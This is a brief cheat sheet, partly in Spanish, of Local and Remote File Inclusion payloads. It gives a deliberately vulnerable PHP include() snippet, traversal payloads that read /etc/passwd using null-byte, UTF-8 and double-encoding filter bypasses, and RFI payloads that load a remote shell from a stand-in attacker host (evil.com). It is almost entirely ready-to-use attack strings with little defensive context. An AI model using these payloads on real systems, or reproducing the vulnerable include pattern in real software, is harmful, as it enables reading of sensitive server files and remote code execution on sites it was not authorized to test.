# File Inclusion

## LFI (Local File Inclusion)

La vulnerabilidad web LFI (Local File Inclusion) permite al atacante leer archivos desde la página web a partir de variables PHP configuradas en el servidor.

### Subir un LFI vía código PHP:

```php
<?php
	$file = $_GET['page'];
	include($file);
?>
```

### Basic payload:

```url
?page=../../../../../../../etc/passwd
```

### Payload with Null Byte:

```url
?page=../../../../../../../../etc/passwd%00
```

### Payload with UTF-8 encoding:

#### Basic payload:

```url
?page=%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd
```

Payload with Null Byte:

```url
?page=%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd%00
```

### Payload with Double Encoding:

#### Basic payload:

```url
?page=%252e%252e%252fetc%252fpasswd
```

#### Payload with Null Byte:

```url
?page=%252e%252e%252fetc%252fpasswd%00
```

### Payloads for Filter Bypass

```url
?page=....//....//etc/passwd
```

```url
?page=..///////..////..//////etc/passwd
```

```url
?page=/%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../%5C../etc/passwd
```

## RFI (Remote File Inclusion)

La vulnerabilidad web RFI (Remote File Inclusion) permite al atacante incluir un archivo ageno al servidor que que lo ejecute de manera correcta desde la página web a partir de variables PHP configuradas en el servidor.

### Basic Payload

```url
?page=http://evil.com/shell.txt
```

### Payload with Null Byte:

```url
?page=http://evil.com/shell.txt%00
```

### Payload with Double Encoding:

```url
?page=http:%252f%252fevil.com%252fshell.txt
```
